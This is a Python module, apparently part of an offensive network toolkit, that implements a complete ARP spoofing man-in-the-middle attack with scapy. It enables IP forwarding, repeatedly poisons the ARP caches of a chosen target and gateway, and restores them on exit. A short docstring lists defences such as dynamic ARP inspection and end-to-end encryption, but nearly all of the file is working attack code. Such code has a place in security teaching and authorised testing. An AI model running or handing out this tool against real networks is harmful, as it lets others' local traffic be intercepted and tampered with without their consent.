"""ARP spoofer (man-in-the-middle).

Poisons the ARP caches of a target and the gateway so that both send their
traffic through the attacker instead of to each other. This is the foundation
of most local-network MITM attacks — the sniffer, DNS spoofer, code injector
and file interceptor all assume you are already in the middle.

Defence: dynamic ARP inspection on managed switches, static ARP entries for
critical hosts, and end-to-end encryption (HTTPS/VPN) so that being in the
middle yields nothing readable.
"""

from __future__ import annotations

import subprocess
import time

import scapy.all as scapy

from ..console import console, is_linux


def get_mac(ip: str) -> str | None:
    """Resolve the MAC address for *ip* via an ARP request."""
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    answered = scapy.srp(broadcast / arp_request, timeout=2, verbose=False)[0]
    if not answered:
        return None
    return answered[0][1].hwsrc


def enable_ip_forwarding() -> None:
    """Forward traffic so the victim keeps working (Linux only)."""
    if not is_linux():
        console.print(
            "[warn]IP forwarding auto-enable is Linux-only; enable it manually on this OS.[/warn]"
        )
        return
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as fh:
            fh.write("1")
    except OSError as exc:
        console.print(f"[err]Could not enable IP forwarding: {exc}[/err]")


def _spoof(target_ip: str, spoof_ip: str) -> None:
    """Tell *target_ip* that we are *spoof_ip*."""
    target_mac = get_mac(target_ip)
    if target_mac is None:
        raise RuntimeError(f"Could not resolve MAC for {target_ip}. Is it online?")
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)


def _restore(dest_ip: str, source_ip: str) -> None:
    """Send the real mapping to repair a poisoned cache."""
    dest_mac = get_mac(dest_ip)
    source_mac = get_mac(source_ip)
    if dest_mac is None or source_mac is None:
        return
    packet = scapy.ARP(
        op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac
    )
    scapy.send(packet, count=4, verbose=False)


def run(target_ip: str, gateway_ip: str, interval: float = 2.0) -> None:
    """Continuously poison both sides until interrupted, then clean up."""
    enable_ip_forwarding()
    console.print(
        f"[info]MITM: [bold]{target_ip}[/bold] <-> [bold]{gateway_ip}[/bold] — Ctrl+C to stop.[/info]"
    )
    sent = 0
    try:
        while True:
            _spoof(target_ip, gateway_ip)
            _spoof(gateway_ip, target_ip)
            sent += 2
            console.print(f"[muted]\\r[+] ARP packets sent: {sent}[/muted]", end="\r")
            time.sleep(interval)
    except KeyboardInterrupt:
        console.print("\n[warn]Stopping — restoring ARP tables...[/warn]")
        _restore(target_ip, gateway_ip)
        _restore(gateway_ip, target_ip)
        console.print("[ok]ARP tables restored. Done.[/ok]")
